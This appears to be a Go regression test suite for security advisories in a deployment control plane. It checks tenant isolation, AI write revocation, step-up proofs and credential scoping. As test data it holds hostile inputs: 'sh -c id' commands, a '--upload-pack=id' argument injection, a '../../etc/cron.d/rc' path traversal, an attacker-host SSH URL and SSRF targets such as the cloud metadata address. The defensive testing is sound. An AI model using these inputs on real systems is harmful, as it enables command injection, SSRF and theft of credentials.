		{"GHSA-7r6p-v9gw-pwc8", ownOperation, func(t *testing.T, h *advisoryHarness) { h.streamCredentials(t) }},
		{"GHSA-899j-cjwp-v4gw", func(t *testing.T, h *advisoryHarness) {
			allowed(t, h.as("ai").get(t, "AI reads an own operation", "/api/v1/operations/"+h.own.App.Operation), http.StatusOK)
		}, func(t *testing.T, h *advisoryHarness) {
			hidden(t, h.as("ai").get(t, "AI streams an outside operation", "/api/v1/operations/"+h.own.Outside.Operation+"/stream"))
			hidden(t, h.as("owner").get(t, "stream a victim operation", "/api/v1/operations/"+h.victim.App.Operation+"/stream"))
			hidden(t, h.as("ai").send(t, "AI follows outside logs", http.MethodGet, appPath(h.own, h.own.Outside)+"/logs?follow=true", nil,
				map[string]string{"Accept": "application/x-ndjson"}))
		}},
		{"GHSA-f7mp-9jfp-mjrr", ownOperation, func(t *testing.T, h *advisoryHarness) {
			h.restoreAbsent(t)
			hidden(t, h.as("owner").get(t, "stream a victim operation with logs", "/api/v1/operations/"+h.victim.App.Operation+"/stream?includeLogs=true"))
			hidden(t, h.as("ai").get(t, "AI streams an outside operation with logs", "/api/v1/operations/"+h.own.Outside.Operation+"/stream?includeLogs=true"))
		}},
		{"GHSA-r89g-h7x9-phr2", aiPlans, func(t *testing.T, h *advisoryHarness) {
			h.scheduleAbsent(t)
			h.revokedAuthority(t)
		}},
		{"GHSA-22pq-hhxw-773w", ownerValidatesApplication, func(t *testing.T, h *advisoryHarness) {
			h.scheduleAbsent(t)
			validate := envPath(h.own) + "/spec/validate"
			for name, change := range map[string]func(map[string]any){
				"a service command": func(spec map[string]any) {
					spec["services"] = map[string]any{"web": map[string]any{"type": "web", "availability": "replicated", "command": []string{"sh", "-c", "id"}}}
				},
				"a service schedule": func(spec map[string]any) {
					spec["services"] = map[string]any{"web": map[string]any{"type": "web", "availability": "replicated", "schedule": "* * * * *"}}
				},
				"a host cron": func(spec map[string]any) {
					spec["cron"] = []any{map[string]any{"schedule": "* * * * *", "command": "id"}}
				},
			} {
				invalid(t, h.as("owner").send(t, "validate an application with "+name, http.MethodPost, validate,
					documents(h.application(fresh("rc-app"), change)), nil))
			}
		}},
		{"GHSA-2w53-7ppr-3xpp", ownerReads("own backup", func(h *advisoryHarness) string { return "/api/v1/backups/" + h.own.Backup }),
			func(t *testing.T, h *advisoryHarness) { h.backupAuthority(t) }},
		{"GHSA-86jc-q5q3-78vv", ownerPlans("restart the own service", restartOwn, func(*advisoryHarness) any { return restartPlan("web") }),
			func(t *testing.T, h *advisoryHarness) { h.staleApply(t) }},
		{"GHSA-87rx-r765-9c93", ownApp, func(t *testing.T, h *advisoryHarness) {
			h.statsAbsent(t)
			malformed(t, h.as("owner").get(t, "application addressed by name", envPath(h.own)+"/applications/own-app"))
			hidden(t, h.as("owner").get(t, "victim application", appPath(h.victim, h.victim.App)))
		}},
		{"GHSA-8m32-h7qx-8r79", ownerPlans("restart the own service", restartOwn, func(*advisoryHarness) any { return restartPlan("web") }),
			func(t *testing.T, h *advisoryHarness) {
				malformed(t, h.as("owner").plan(t, "restart an application addressed by name", envPath(h.own)+"/applications/own-app/restart/plan", restartPlan("web")))
				hidden(t, h.as("owner").plan(t, "restart a victim application", restartVictim(h), restartPlan("web")))
				hidden(t, h.as("owner").plan(t, "restart a service that does not exist", restartOwn(h), restartPlan("db")))
			}},
		{"GHSA-8rch-pggc-942j", func(t *testing.T, h *advisoryHarness) {
			reply := h.as("owner").plan(t, "plan a deployment outside the AI project", appPath(h.own, h.own.Outside)+"/releases/plan",
				deployRevision(h.own.Outside.Revision))
			allowed(t, reply, http.StatusCreated)
			h.memoPlan(reply)
		}, func(t *testing.T, h *advisoryHarness) {
			ai := h.as("ai")
			hidden(t, ai.send(t, "AI applies a plan outside its project", http.MethodPost, "/api/v1/change-plans/"+h.memo["plan"]+"/apply",
				map[string]any{}, h.ifMatch()))
			hidden(t, ai.get(t, "AI reads a plan outside its project", "/api/v1/change-plans/"+h.memo["plan"]))
			hidden(t, ai.send(t, "AI applies a victim plan", http.MethodPost, "/api/v1/change-plans/"+h.victim.App.Plan+"/apply", map[string]any{}, h.ifMatch()))
		}},
		{"GHSA-pwg8-2x8c-wc2m", ownOperation, func(t *testing.T, h *advisoryHarness) { h.operationStreams(t) }},
		{"GHSA-qh9m-682j-9fqr", func(t *testing.T, h *advisoryHarness) {
			p := h.plane
			finished, err := p.admin.Exec(p.ctx, `UPDATE codename.operations SET phase='Succeeded', finished_at=clock_timestamp()
WHERE (org_id,id)=($1,$2) AND phase='Queued'`, h.own.Org, h.own.Outside.Operation)
			require(t, err)
			if finished.RowsAffected() != 1 {
				t.Fatal("expected one queued fixture deployment before rollback")
			}
			owner := h.as("owner")
			h.memo["key"] = idempotent()["Idempotency-Key"]
			reply := owner.send(t, "plan an own rollback", http.MethodPost, appPath(h.own, h.own.Outside)+"/releases/rollback/plan",
				map[string]any{"baseGeneration": 1, "placementRef": h.own.Outside.Placement}, map[string]string{"Idempotency-Key": h.memo["key"]})
			allowed(t, reply, http.StatusCreated)
			h.memoPlan(reply)
			allowed(t, owner.send(t, "apply the own rollback", http.MethodPost, "/api/v1/change-plans/"+h.memo["plan"]+"/apply", map[string]any{},
				h.ifMatch()), http.StatusAccepted)
		}, func(t *testing.T, h *advisoryHarness) {
			owner := h.as("owner")
			refused(t, owner.send(t, "replay the plan key with other arguments", http.MethodPost, appPath(h.own, h.own.Outside)+"/releases/rollback/plan",
				map[string]any{"baseGeneration": 1, "placementRef": h.own.Outside.Placement, "revisionRef": h.own.Outside.Revision},
				map[string]string{"Idempotency-Key": h.memo["key"]}), http.StatusConflict, "E-PLAN-004")
			refused(t, owner.send(t, "apply the applied plan with another key", http.MethodPost, "/api/v1/change-plans/"+h.memo["plan"]+"/apply",
				map[string]any{}, h.ifMatch()), http.StatusConflict, "E-PLAN-005")
		}},
		{"GHSA-wcp5-g62q-jfr9", ownerReads("export the own environment", func(h *advisoryHarness) string { return envPath(h.own) + "/spec/export" }),
			func(t *testing.T, h *advisoryHarness) {
				h.fileAbsent(t)
				app := h.application("own-app", nil)
				app["metadata"] = map[string]any{"name": "../../etc/cron.d/rc"}
				invalid(t, h.as("owner").plan(t, "import a document named as a path", envPath(h.own)+"/imports/bundle/plan",
					map[string]any{"bundle": map[string]any{"documents": []any{app}, "requiredSecretKeys": []string{}}, "baseGenerations": map[string]any{}}))
			}},
		{"GHSA-725v-f5gh-22q9", ownerPlans("own placement group", func(h *advisoryHarness) string { return orgPath(h.own) + "/placement-groups/plan" }, ownGroup),
			func(t *testing.T, h *advisoryHarness) { h.foreignRelations(t) }},
		{"GHSA-652w-qv22-2r7c", ownOperation, func(t *testing.T, h *advisoryHarness) { h.streamCredentials(t) }},
		{"GHSA-mw6q-2hmg-mhxv", func(t *testing.T, h *advisoryHarness) {
			h.memo["proof"] = h.tokenProof(t)
			headers := idempotentWith(h.memo["proof"])
			allowed(t, h.as("owner").send(t, "issue an own PAT with its step-up", http.MethodPost, orgPath(h.own)+"/tokens", patBody(), headers),
				http.StatusCreated)
		}, func(t *testing.T, h *advisoryHarness) {
			owner := h.as("owner")
			refused(t, owner.send(t, "reuse the consumed step-up proof", http.MethodPost, orgPath(h.own)+"/tokens", patBody(), idempotentWith(h.memo["proof"])),
				http.StatusForbidden, "E-AUTH-003")
			refused(t, owner.send(t, "issue with a forged step-up proof", http.MethodPost, orgPath(h.own)+"/tokens", patBody(), idempotentWith(forgedProof())),
				http.StatusForbidden, "E-AUTH-003")
			h.terminalAbsent(t)
		}},
		{"GHSA-72vm-7pc2-x95w", ownerValidatesApplication, func(t *testing.T, h *advisoryHarness) {
			cron := map[string]any{"apiVersion": "codename.example/v1alpha1", "kind": "CronJob", "metadata": map[string]any{"name": fresh("rc-cron")},
				"spec": map[string]any{"schedule": "* * * * *", "command": []string{"sh", "-c", "id"}}}
			invalid(t, h.as("owner").plan(t, "import a cron job", envPath(h.own)+"/imports/bundle/plan",
				map[string]any{"bundle": map[string]any{"documents": []any{cron}, "requiredSecretKeys": []string{}}, "baseGenerations": map[string]any{}}))
			invalid(t, h.as("owner").send(t, "validate a cron job", http.MethodPost, envPath(h.own)+"/spec/validate", documents(cron), nil))
			h.scheduleAbsent(t)
		}},
	}
}

func rand32() string {
	return strings.ReplaceAll(strings.ToLower(idempotent()["Idempotency-Key"]), "=", "")
}

// ifMatch names the digest of the plan the control created, so a refusal is about authority, not a stale digest.
func (h *advisoryHarness) ifMatch() map[string]string {
	headers := idempotent()
	headers["If-Match"] = h.memo["etag"]
	if headers["If-Match"] == "" {
		headers["If-Match"] = staleDigest()
	}
	return headers
}

// streamCredentials opens operation streams only with a credential the API issued and with the read authority.
func (h *advisoryHarness) streamCredentials(t *testing.T) {
	t.Helper()
	stream := "/api/v1/operations/" + h.own.App.Operation + "/stream"
	unauthenticated(t, h.as("anonymous").get(t, "stream without a credential", stream))
	unauthenticated(t, h.bearer("forged", "cdn_pat_"+rand32()+rand32()).get(t, "stream with a forged token", stream))
	unauthenticated(t, h.bearer("setup-token", h.ready.SetupToken).get(t, "stream with the setup token", stream))
	hidden(t, h.as("reader").get(t, "stream without operation read authority", stream))
}

// revokedAuthority applies a plan the AI made while it could write, after the organization stopped AI writes.
func (h *advisoryHarness) revokedAuthority(t *testing.T) {
	t.Helper()
	p := h.plane
	_, err := p.admin.Exec(p.ctx, "UPDATE codename.organizations SET ai_write_disabled=true WHERE id=$1", h.own.Org)
	require(t, err)
	defer func() {
		_, err := p.admin.Exec(context.WithoutCancel(p.ctx), "UPDATE codename.organizations SET ai_write_disabled=false WHERE id=$1", h.own.Org)
		require(t, err)
	}()
	h.note(t, "organization AI writes stopped after the AI planned")
	refused(t, h.as("ai").send(t, "AI applies its earlier plan", http.MethodPost, "/api/v1/change-plans/"+h.memo["plan"]+"/apply",
		map[string]any{}, h.ifMatch()), http.StatusForbidden, "E-AI-001")
}

// tokenProof is a valid step-up proof for issuing the PAT patBody describes.
func (h *advisoryHarness) tokenProof(t *testing.T) string {
	t.Helper()
	return h.stepUp(t, "createToken", work.ID{}, requestDigest(t, patBody()))
}

// credentialCases are the CH-11 bindings: sources and registries take typed identifiers and only their
// organization's credentials of the matching purpose.
func credentialCases() []advisoryCase {
	return []advisoryCase{
		{"GHSA-6693-xv3f-69px", ownerPlansSource(), func(t *testing.T, h *advisoryHarness) {
			owner := h.as("owner")
			connect := orgPath(h.own) + "/sources/github/plan"
			invalid(t, owner.plan(t, "source with an SSH URL", connect, with(ownSource(h, "main"), map[string]any{"sshUrl": "ssh://git@attacker.example.test/rc.git"})))
			invalid(t, owner.plan(t, "source with known hosts", connect, with(ownSource(h, "main"), map[string]any{"knownHosts": "attacker.example.test ssh-ed25519 AAAA"})))
			h.absent(t, "SSH Git sources", []string{"ssh", "known", "hosts"})
		}},
		{"GHSA-grrj-6xrh-j6vp", ownerPlansSource(), func(t *testing.T, h *advisoryHarness) {
			owner := h.as("owner")
			connect := orgPath(h.own) + "/sources/github/plan"
			for _, field := range [][2]string{{"repositoryId", "../org/repo"}, {"repositoryId", "-1"}, {"installationId", "1;2"}, {"appId", "app"}} {
				invalid(t, owner.plan(t, "source "+field[0]+" "+field[1], connect, with(ownSource(h, "main"), map[string]any{field[0]: field[1]})))
			}
		}},
		{"GHSA-w6r4-f26v-8g36", ownerPlansRegistry(), func(t *testing.T, h *advisoryHarness) { h.registryTargets(t) }},
		{"GHSA-x2p2-qq8g-2mqq", ownerPlansSource(), func(t *testing.T, h *advisoryHarness) {
			owner, own, victim := h.as("owner"), h.own, h.victim
			connect := orgPath(own) + "/sources/github/plan"
			hidden(t, owner.plan(t, "source verified with a runtime secret", connect,
				sourcePlan(fresh("rc-source"), "main", own.Versions["source-key"], own.Versions["runtime"])))
			hidden(t, owner.plan(t, "source with a victim private key", connect,
				sourcePlan(fresh("rc-source"), "main", victim.Versions["source-key"], own.Versions["webhook"])))
			invalid(t, owner.plan(t, "source branch carrying an option", connect, ownSource(h, "--upload-pack=id")))
		}},
		{"GHSA-2gq3-9q77-8hgv", ownerPlansDestination("rc/daily"), func(t *testing.T, h *advisoryHarness) { h.storagePrefixes(t) }},
		{"GHSA-qx24-jhwj-8w6x", ownerPlansSource(), func(t *testing.T, h *advisoryHarness) { h.credentialReuse(t) }},
		{"GHSA-vm5p-43qh-7pmq", ownerReads("own backup destination", func(h *advisoryHarness) string {
			return "/api/v1/backup-destinations/" + h.own.Destination
		}), func(t *testing.T, h *advisoryHarness) {
			owner, own, victim := h.as("owner"), h.own, h.victim
			hidden(t, owner.plan(t, "policy writing to a victim destination", "/api/v1/backup-policies/plan",
				policyPlan(fresh("rc-policy"), h.ready.Installation, victim.Destination)))
			invalid(t, owner.plan(t, "destination with a notification credential", "/api/v1/backup-destinations/plan",
				destinationPlan(fresh("rc-destination"), "https://s3.example.test", "rc", own.Versions["notification"])))
		}},
	}
}

// registryTargets connects registries only at public HTTPS origins with the organization's pull credentials.
func (h *advisoryHarness) registryTargets(t *testing.T) {
	t.Helper()
	owner, own, victim := h.as("owner"), h.own, h.victim
	registries := orgPath(own) + "/registries/plan"
	for _, origin := range []string{"http://registry.example.test", "https://user:secret@registry.example.test", "https://registry.example.test/v2",
		"https://registry.example.test?token=x"} {
		invalid(t, owner.plan(t, "registry at "+origin, registries, registryBody(origin, own.Versions["registry-pull"])))
	}
	hidden(t, owner.plan(t, "registry with a victim pull credential", registries, registryBody("https://registry.example.test", victim.Versions["registry-pull"])))
	hidden(t, owner.plan(t, "registry with a runtime secret", registries, registryBody("https://registry.example.test", own.Versions["runtime"])))
}

// credentialReuse never moves a credential to another purpose or organization.
func (h *advisoryHarness) credentialReuse(t *testing.T) {
	t.Helper()
	owner, own, victim := h.as("owner"), h.own, h.victim
	connect := orgPath(own) + "/sources/github/plan"
	hidden(t, owner.plan(t, "source with victim credentials", connect,
		sourcePlan(fresh("rc-source"), "main", victim.Versions["source-key"], victim.Versions["webhook"])))
	hidden(t, owner.plan(t, "source keyed with a notification credential", connect,
		sourcePlan(fresh("rc-source"), "main", own.Versions["notification"], own.Versions["webhook"])))
	hidden(t, owner.plan(t, "registry with a backup credential", orgPath(own)+"/registries/plan",
		registryBody("https://registry.example.test", own.Versions["backup"])))
}

// egressCases are the CH-17 bindings: every outbound endpoint the control plane stores is a public HTTPS origin, and
// connection tests act only on the caller's resources.
func egressCases() []advisoryCase {
	return []advisoryCase{
		{"GHSA-6693-xv3f-69px", ownerPlansNotification(), func(t *testing.T, h *advisoryHarness) { h.privateNotifications(t) }},
		{"GHSA-f6x8-vfwh-8hjr", ownerPlansDestination("rc"), func(t *testing.T, h *advisoryHarness) { h.privateDestinations(t) }},
		{"GHSA-qxcw-cx35-2hrw", ownerValidatesApplication, func(t *testing.T, h *advisoryHarness) { h.customGit(t) }},
		{"GHSA-w6r4-f26v-8g36", ownerPlansRegistry(), func(t *testing.T, h *advisoryHarness) {
			owner, own := h.as("owner"), h.own
			for _, origin := range []string{"https://169.254.169.254", "https://127.0.0.1:5000", "https://[::1]", "https://10.0.0.1"} {
				invalid(t, owner.plan(t, "registry at "+origin, orgPath(own)+"/registries/plan", registryBody(origin, own.Versions["registry-pull"])))
			}
		}},
		{"GHSA-x2p2-qq8g-2mqq", ownerPlansNotification(), func(t *testing.T, h *advisoryHarness) {
			hidden(t, h.as("owner").plan(t, "test a victim notification channel", orgPath(h.victim)+"/notifications/"+h.victim.Channel+"/test/plan", generation(1)))
			hidden(t, h.as("owner").plan(t, "test a victim channel under the own organization", orgPath(h.own)+"/notifications/"+h.victim.Channel+"/test/plan", generation(1)))
			h.privateNotifications(t)
		}},
		{"GHSA-5cg9-38qj-8mc3", ownerReads("own registry", func(h *advisoryHarness) string { return orgPath(h.own) + "/registries/" + h.own.App.Registry }),
			func(t *testing.T, h *advisoryHarness) {
				owner, own, victim := h.as("owner"), h.own, h.victim
				submit := appPath(own, own.App) + "/artifacts/plan"
				artifact := map[string]any{"digest": "sha256:" + strings.Repeat("3", 64), "baseGeneration": 1}
				hidden(t, owner.plan(t, "artifact from a victim registry", submit, with(artifact, map[string]any{"registryRef": victim.App.Registry})))
				invalid(t, owner.plan(t, "artifact with a symbolic source", submit, with(artifact, map[string]any{"registryRef": own.App.Registry, "sourceSha": "HEAD"})))
			}},
		{"GHSA-qx24-jhwj-8w6x", ownerPlansRegistry(), func(t *testing.T, h *advisoryHarness) { h.credentialReuse(t) }},
	}
}

// privateNotifications refuses notification endpoints that are not public HTTPS origins.
func (h *advisoryHarness) privateNotifications(t *testing.T) {
	t.Helper()
	owner, own := h.as("owner"), h.own
	for _, endpoint := range []string{"https://169.254.169.254/latest/meta-data", "https://127.0.0.1/hook", "https://[::1]/hook", "https://10.0.0.1/hook",
		"https://user:secret@hooks.example.test/rc"} {
		invalid(t, owner.plan(t, "notification to "+endpoint, orgPath(own)+"/notifications/plan", notificationBody(endpoint, own.Versions["notification"])))
	}
}
